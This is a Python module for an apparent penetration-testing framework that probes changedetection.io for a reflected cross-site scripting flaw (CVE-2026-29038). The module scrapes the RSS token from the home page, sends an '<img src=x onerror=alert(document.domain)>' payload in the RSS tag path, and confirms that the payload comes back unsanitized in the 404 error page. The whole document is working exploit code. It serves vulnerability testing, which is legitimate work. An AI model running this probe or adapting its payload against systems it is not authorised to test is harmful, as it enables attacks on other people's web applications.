#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-29038 — changedetection.io RSS tag reflected XSS."""

from __future__ import annotations

import re
from urllib.parse import quote

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "changedetection.io CVE-2026-29038 XSS probe",
        "description": "RSS tag path reflects img onerror payload in error HTML.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-29038"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-29038"],
        "tags": ["changedetection", "xss", "cve-2026-29038", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["risk_signals"],
            "chain": {
                "suggested_followups": [
                    "scanner/http/changedetection_cve_2026_29038_detect",
                ],
            },
        },
    }

    def run(self):
        home = self.http_request("GET", "/", allow_redirects=False)
        if not home:
            return False
        m = re.search(r"rss\?token=([a-f0-9]{32})", home.text or "")
        if not m:
            print_error("RSS token not found")
            return False
        token = m.group(1)
        tag = quote("<img src=x onerror=alert(document.domain)>", safe="")
        path = f"/rss/tag/{tag}?token={token}"
        r = self.http_request("GET", path, allow_redirects=False)
        if not r or int(r.status_code or 0) != 404:
            print_error("Expected 404 RSS tag response")
            return False
        body = r.text or ""
        if "Tag with UUID <img src=x onerror=alert(document.domain)> not found" not in body:
            print_error("XSS reflection missing")
            return False
        print_success("RSS tag UUID reflected unsanitized")
        self.set_info(severity="medium", cve="CVE-2026-29038")
        return True